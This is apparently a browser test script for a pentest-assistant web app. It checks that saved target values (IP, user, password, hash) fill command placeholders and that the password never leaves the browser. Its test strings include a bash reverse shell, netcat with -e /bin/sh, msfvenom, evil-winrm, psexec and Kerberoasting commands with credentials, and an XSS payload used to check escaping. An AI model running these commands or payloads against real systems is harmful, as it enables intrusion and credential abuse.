// "My target" panel (2026-11-23): values saved in the browser are filled into command boxes, the model is told
// the public ones only, and the secrets never go on the wire.   node test_target.js   (needs dev_server.py)
const T = require('./lib');
let fails = 0, n = 0;
const ok = (name, cond, detail) => { n++; if (!cond) { fails++; console.log('FAIL', name, detail === undefined ? '' : JSON.stringify(detail)); } else console.log('ok  ', name); };
const TGT = { ip: '10.10.10.5', me: '10.10.14.7', domain: 'corp.local', user: 'svc_sql', password: 'S3cret!pw', hash: 'aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0' };
(async () => {
  const b = await T.launch();
  const { c, page } = await T.ctx(b, { mock: 'new_shape' });
  await page.goto(T.BASE + '/');
  const setT = t => page.evaluate(t => { TF.forEach(f => { TGT[f] = t[f] || ''; }); TGT_VER++; }, t);
  const fill = (code, tvm) => page.evaluate(([c, m]) => { const r = tvFill(c, m); return r ? r.text : null; }, [code, tvm || null]);
  // render markdown the way draw() does (blocks -> DOM -> exact code text -> target values) and read the boxes back
  const R = (src, done = true) => page.evaluate(([s, dn]) => {
    const doc = buildDoc(s, null, dn), d = document.createElement('div'); d.innerHTML = doc.blocks.join('');
    d.querySelectorAll('code[data-ci]').forEach(c => { const v = doc.codes[+c.dataset.ci]; if (typeof v === 'string' && c.textContent !== v) c.textContent = v; });
    tvApply(d);
    return { pres: [...d.querySelectorAll('.cblock')].filter(x => !x.classList.contains('same') || x.classList.contains('shown')).map(x => x.querySelector('pre').textContent),
      all: [...d.querySelectorAll('pre')].map(p => p.textContent), raw: doc.codes, same: d.querySelectorAll('.cblock.same').length,
      btn: [...d.querySelectorAll('.cb-tv')].map(x => x.textContent), marks: [...d.querySelectorAll('mark.tv')].map(x => x.textContent), text: d.textContent, html: d.innerHTML };
  }, [src, done]);

  await setT({});
  ok('no target saved: nothing is filled', await fill('nmap -sV <target>') === null);
  let r = await R('Lead sentence that is long enough to be a lead paragraph here.\n\n```\nnmap -sV <target>\n```');
  ok('no target saved: the box is the source command, no button', r.pres[0] === 'nmap -sV <target>' && r.btn.length === 0 && r.marks.length === 0, r);

  await setT(TGT);
  // unambiguous names, every bracket style
  ok('<target> / <user> / <password>', await fill('evil-winrm -i <target> -u <user> -p <password>') === 'evil-winrm -i 10.10.10.5 -u svc_sql -p S3cret!pw');
  ok('<TARGET-IP>, <target_ip>, {{rhost}}, {RHOST}', await fill('a <TARGET-IP> b <target_ip> c {{rhost}} d {RHOST}') === 'a 10.10.10.5 b 10.10.10.5 c 10.10.10.5 d 10.10.10.5');
  ok('<LHOST> and <attacker-ip> are the reader\'s own IP', await fill('msfvenom LHOST=<LHOST> ; nc <attacker-ip> 4444') === 'msfvenom LHOST=10.10.14.7 ; nc 10.10.14.7 4444');
  ok('<domain>/<username>:<password> and -hashes :<nthash>', await fill('GetUserSPNs.py <domain>/<username>:<password> -dc-ip <dc-ip> -hashes :<nthash>') === 'GetUserSPNs.py corp.local/svc_sql:S3cret!pw -dc-ip <dc-ip> -hashes :31d6cfe0d16ae931b73c59d7e0c089c0');
  ok('a hash saved as LM:NT is split for <LMHASH>:<NTHASH>; <nthash> alone gets the NT half; <hash> gets all of it', await fill('x -hashes <LMHASH>:<NTHASH> ; y -H <nthash> ; z <hash>', [['<LMHASH>', 'hash', 't'], ['<NTHASH>', 'hash', 't']]) === 'x -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 ; y -H 31d6cfe0d16ae931b73c59d7e0c089c0 ; z ' + TGT.hash);
  ok('only an NT hash saved: the LM half stays a placeholder', await page.evaluate(() => { const k = TGT.hash; TGT.hash = '31d6cfe0d16ae931b73c59d7e0c089c0'; const r = tvFill('x -hashes <LMHASH>:<NTHASH>', [['<LMHASH>', 'hash', 't'], ['<NTHASH>', 'hash', 't']]); TGT.hash = k; return r && r.text; }) === 'x -hashes <LMHASH>:31d6cfe0d16ae931b73c59d7e0c089c0');
  ok('$TARGET and ${LHOST} (upper-case shell style)', await fill('nmap $TARGET; nc ${LHOST} 9001') === 'nmap 10.10.10.5; nc 10.10.14.7 9001');
  // things that must be left alone
  ok('$USER, $PWD, $HOME are real shell variables', await fill('echo $USER $PWD $HOME') === null);
  ok('a PowerShell script variable is not a placeholder', await fill('$password = ConvertTo-SecureString "x"\nNew-Object PSCredential($user, $password)') === null);
  ok('a variable the command sets itself is left alone', await fill('TARGET=10.129.2.1\nnmap $TARGET') === null && await fill('export LHOST=1.2.3.4; nc $LHOST 1') === null);
  ok('XML is not a placeholder', await fill('<creds><user>admin</user><password>x</password></creds>') === null);
  ok('an unknown placeholder stays', await fill('gobuster dir -u http://<target>/ -w <wordlist>') === 'gobuster dir -u http://10.10.10.5/ -w <wordlist>');
  ok('a bare <IP> is ambiguous and stays', await fill('nc <IP> <PORT> -e /bin/sh') === null && await fill('curl http://<ip>/x') === null);
  ok('LHOST=<IP> / RHOSTS <ip> are decided by what is in front', await fill('msfvenom -p x LHOST=<IP> LPORT=<PORT>') === 'msfvenom -p x LHOST=10.10.14.7 LPORT=<PORT>' && await fill('set RHOSTS <ip>') === 'set RHOSTS 10.10.10.5');
  ok('a field that is not saved leaves its placeholder', await page.evaluate(() => { const k = TGT.user; TGT.user = ''; const r = tvFill('ssh <user>@<target>'); TGT.user = k; return r && r.text; }) === 'ssh <user>@10.10.10.5');
  // the answer's own "Fill in:" list decides the ambiguous ones
  ok('tag "→ yours: your IP" fills <IP>', await fill('bash -i >& /dev/tcp/<IP>/<PORT> 0>&1', [['<IP>', 'me', 't']]) === 'bash -i >& /dev/tcp/10.10.14.7/<PORT> 0>&1');
  ok('tag beats the name table', await fill('wget http://<host>/a', [['<host>', 'me', 't']]) === 'wget http://10.10.14.7/a');
  ok('tagged upper-case words: DOMAIN/USER:PASSWORD@TARGET', await fill('psexec.py DOMAIN/USER:PASSWORD@TARGET -USER x', [['DOMAIN', 'domain', 't'], ['USER', 'user', 't'], ['PASSWORD', 'password', 't'], ['TARGET', 'ip', 't']]) === 'psexec.py corp.local/svc_sql:S3cret!pw@10.10.10.5 -USER x');
  ok('untagged upper-case words stay', await fill('psexec.py DOMAIN/USER:PASSWORD@TARGET') === null);

  const md = 'Lead sentence that is long enough to be a lead paragraph here.\n\n```\nnmap -sV <IP>\n```\n\n## Reverse Shell\n\n- **Callback:** run it on the target.\n\n```\nbash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\n```\n\n**Fill in:**\n- **<IP>**: the target\'s IP address, e.g. 10.10.10.5 → yours: target IP\n- **<LHOST>**: your tun0 address → yours: your IP\n- **<LPORT>**: the port your listener is on, e.g. 4444\n\n**Example:**\n\n```\nnmap -sV 10.10.10.5\n```';
  r = await R(md);
  ok('answer with tags: boxes show the saved values', r.pres[0] === 'nmap -sV 10.10.10.5' && r.pres[1] === 'bash -i >& /dev/tcp/10.10.14.7/<LPORT> 0>&1', r.pres);
  ok('the command as the source wrote it is kept for every other check', r.raw[0] === 'nmap -sV <IP>' && r.raw[1] === 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1', r.raw);
  ok('an Example equal to the filled main command is not printed a second time', r.all.length === 2 && !/Example/.test(r.text), r.all);
  ok('each filled box has the "Your target" switch and marked values', r.btn.length === 2 && r.marks.join('|') === '10.10.10.5|10.10.14.7', [r.btn, r.marks]);
  r = await R('Lead sentence that is long enough to be a lead paragraph here.\n\n```\nnmap -sV <target>\n```\n\n## More\n\n- **Again:** same scan.\n\n```\nnmap -sV 10.10.10.5\n```');
  ok('a later box equal to an earlier FILLED box folds as "same command as above"', r.same === 1, r);
  r = await R('Lead sentence that is long enough to be a lead paragraph here.\n\n```\nnc <IP> 4444\n```\n\n**Fill in:**\n- **<IP>**: the IP of your attacker machine (tun0), e.g. 10.10.14.7');
  ok('no tag, but the explanation only talks about the reader\'s machine -> own IP', r.pres[0] === 'nc 10.10.14.7 4444', r.pres);
  r = await R('Lead sentence that is long enough to be a lead paragraph here.\n\n```\nnc <IP> 4444\n```\n\n**Fill in:**\n- **<IP>**: the target IP, or your tun0 IP when it is a listener');
  ok('an explanation that names both sides fills nothing', r.pres[0] === 'nc <IP> 4444' && r.btn.length === 0, r.pres);
  // the question names another machine than the panel: what was typed just now wins over what was saved earlier
  const RQ = (q, src) => page.evaluate(([q, s]) => { const doc = buildDoc(s, { q: q, cites: [], hits: [], val: { unver: [] }, fillOpen: new Set(), sameOpen: new Set() }, true), d = document.createElement('div'); d.innerHTML = doc.blocks.join('');
    d.querySelectorAll('code[data-ci]').forEach(c => { const v = doc.codes[+c.dataset.ci]; if (typeof v === 'string' && c.textContent !== v) c.textContent = v; }); tvApply(d);
    return [...d.querySelectorAll('pre')].map(p => p.textContent); }, [q, src]);
  const one = 'Lead sentence that is long enough to be a lead paragraph here.\n\n```\nnmap -sV <target> ; nc <LHOST> 4444\n```';
  ok('question gives another IP than the saved target: the question\'s IP is used', (await RQ('port 445 is open on 10.129.14.128, what next', one))[0] === 'nmap -sV 10.129.14.128 ; nc 10.10.14.7 4444', await RQ('port 445 is open on 10.129.14.128, what next', one));
  ok('question repeats the saved IPs: nothing changes', (await RQ('scan 10.10.10.5 from 10.10.14.7', one))[0] === 'nmap -sV 10.10.10.5 ; nc 10.10.14.7 4444');
  ok('question with two other IPs: too unclear, the target IP is left as a placeholder', (await RQ('pivot from 10.129.1.1 to 172.16.5.5', one))[0] === 'nmap -sV <target> ; nc 10.10.14.7 4444', await RQ('pivot from 10.129.1.1 to 172.16.5.5', one));
  ok('a version number in the question is not an IP', (await RQ('exploit for apache 2.4.49 on linux', one))[0] === 'nmap -sV 10.10.10.5 ; nc 10.10.14.7 4444');
  await setT(Object.assign({}, TGT, { ip: '<img src=x onerror=window.__x=1>' }));
  r = await R('Lead sentence that is long enough to be a lead paragraph here.\n\n```\nnmap <target>\n```');
  ok('a value is text, never markup', r.pres[0] === 'nmap <img src=x onerror=window.__x=1>' && !/<img/.test(r.html) && !(await page.evaluate(() => window.__x)), r.html.slice(0, 300));

  // the real page: panel -> storage -> request -> boxes -> copy -> switch back
  await setT({});
  await page.click('#tgtbtn');
  ok('the panel opens from the toggle row', await page.isVisible('#tgt') && await page.getAttribute('#tgtbtn', 'aria-expanded') === 'true');
  for (const [f, v] of [['ip', 'backup-host'], ['me', TGT.me], ['user', TGT.user], ['password', TGT.password]]) await page.fill(`#tgt input[data-tf="${f}"]`, v);
  await page.click('#tgtdone');
  ok('saved in this browser; the button shows the target', JSON.parse(await page.evaluate(() => localStorage.getItem('foothold-target'))).ip === 'backup-host' && (await page.textContent('#tgtlab')) === 'backup-host' && !(await page.isVisible('#tgt')));
  await T.resetLog(); page._reqs.length = 0;
  await T.ask(page, 'how do i pack a folder'); await T.done(page);
  const req = page._reqs.find(u => u.includes('/api/ai')) || '';
  ok('the request tells the model the public values', /[?&]t_ip=backup-host(&|$)/.test(req) && /t_me=10\.10\.14\.7/.test(req) && /t_user=svc_sql/.test(req) && /t_pw=1/.test(req) && !/t_hash/.test(req), req);
  ok('the password itself is never sent', !page._reqs.some(u => u.includes('S3cret') || u.includes(encodeURIComponent('S3cret!pw'))), page._reqs.filter(u => u.includes('S3cret')));
  ok('the address bar does not carry the target', !/backup-host|t_ip|S3cret/.test(page.url()), page.url());
  ok('the footer says the answer was written for the target', /your target/.test(await page.textContent('#ovfoot')));
  const key1 = await page.evaluate(() => CUR.key);
  await page.evaluate(() => { TGT.ip = '10.10.10.99'; tgtChanged(); });
  ok('another target is another cache entry', await page.evaluate(() => cacheKey(CUR.q, 'default', curOpts())) !== key1);
  // mock answer has <folder> / <archive>: nothing of ours to fill, so no switch and the commands are untouched
  const exp = T.expectOf('new_shape');
  ok('an answer without target placeholders is shown unchanged', (await page.$$eval('#ovbody .cb-tv', x => x.length)) === 0 && (await page.$eval('#ovbody pre', p => p.textContent)) === T.fences(exp.md)[0], await page.$eval('#ovbody pre', p => p.textContent));
  // put a target placeholder on screen through the real draw() and use the box
  await page.evaluate(() => { CUR.acc = 'Lead sentence that is long enough to be a lead paragraph here.\n\n```\nssh <user>@<target>\n```\n'; CUR.prev = []; draw(CUR); });
  ok('draw(): the box on screen is filled', (await page.$eval('#ovbody pre', p => p.textContent)) === 'ssh svc_sql@10.10.10.99');
  await page.click('#ovbody .copybtn'); await page.waitForTimeout(80);
  ok('Copy takes what the box shows', (await page.evaluate(() => navigator.clipboard.readText())) === 'ssh svc_sql@10.10.10.99');
  await page.click('#ovbody .cb-tv');
  ok('the switch shows the command as the source wrote it', (await page.$eval('#ovbody pre', p => p.textContent)) === 'ssh <user>@<target>' && (await page.textContent('#ovbody .cb-tv')) === 'Use my target');
  await page.evaluate(() => { CUR.prev = []; draw(CUR); });
  ok('and it stays that way after a redraw', (await page.$eval('#ovbody pre', p => p.textContent)) === 'ssh <user>@<target>');
  await page.click('#ovbody .cb-tv');
  await page.click('#tgtbtn'); await page.fill('#tgt input[data-tf="user"]', 'administrator');
  ok('editing a value updates the answer on screen without a new request', (await page.$eval('#ovbody pre', p => p.textContent)) === 'ssh administrator@10.10.10.99' && (await T.log()).length === 1, await T.log());
  await page.click('#tgtclear');
  ok('Clear all: boxes go back to the source text, storage is emptied', (await page.$eval('#ovbody pre', p => p.textContent)) === 'ssh <user>@<target>' && (await page.evaluate(() => localStorage.getItem('foothold-target'))) === null && (await page.$$eval('#ovbody .cb-tv', x => x.length)) === 0);
  // phone width: the toggle row with the extra button still fits
  const { page: ph } = await T.ctx(b, { mock: 'new_shape', w: 390, h: 800 });
  await ph.goto(T.BASE + '/'); await T.ask(ph, 'how do i pack a folder'); await T.done(ph);
  ok('phone width: no sideways scroll with the new button', await ph.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth), await ph.evaluate(() => [document.documentElement.scrollWidth, window.innerWidth]));
  await ph.click('#tgtbtn');
  ok('phone width: the panel fits', await ph.evaluate(() => { const r = document.querySelector('#tgt').getBoundingClientRect(); return r.left >= 0 && r.right <= window.innerWidth && document.documentElement.scrollWidth <= window.innerWidth; }));
  await T.shot(ph, 'target_phone'); await page.click('#tgtbtn').catch(() => {}); await T.shot(page, 'target_desktop');
  console.log(`\n${n} checks, ${fails} failures; page errors: ${JSON.stringify(page._errors.concat(ph._errors))}`);
  await b.close();
  process.exit(fails || page._errors.length || ph._errors.length ? 1 : 0);
})().catch(e => { console.error(e); process.exit(2); });
